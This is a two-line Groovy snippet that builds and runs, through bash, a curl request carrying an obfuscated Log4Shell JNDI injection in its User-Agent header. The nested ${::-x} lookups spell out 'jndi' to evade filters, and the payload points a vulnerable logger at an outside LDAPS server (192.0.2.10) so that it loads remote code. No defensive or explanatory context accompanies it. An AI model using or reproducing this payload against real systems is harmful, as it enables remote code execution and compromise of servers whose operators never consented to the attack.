String cmd = 'curl -H "User-Agent: ${${::-j}${::-n}${::-d}${::-i}:ldaps://192.0.2.10/a}" http://internal.example.invalid/'
['bash','-lc',cmd].execute()
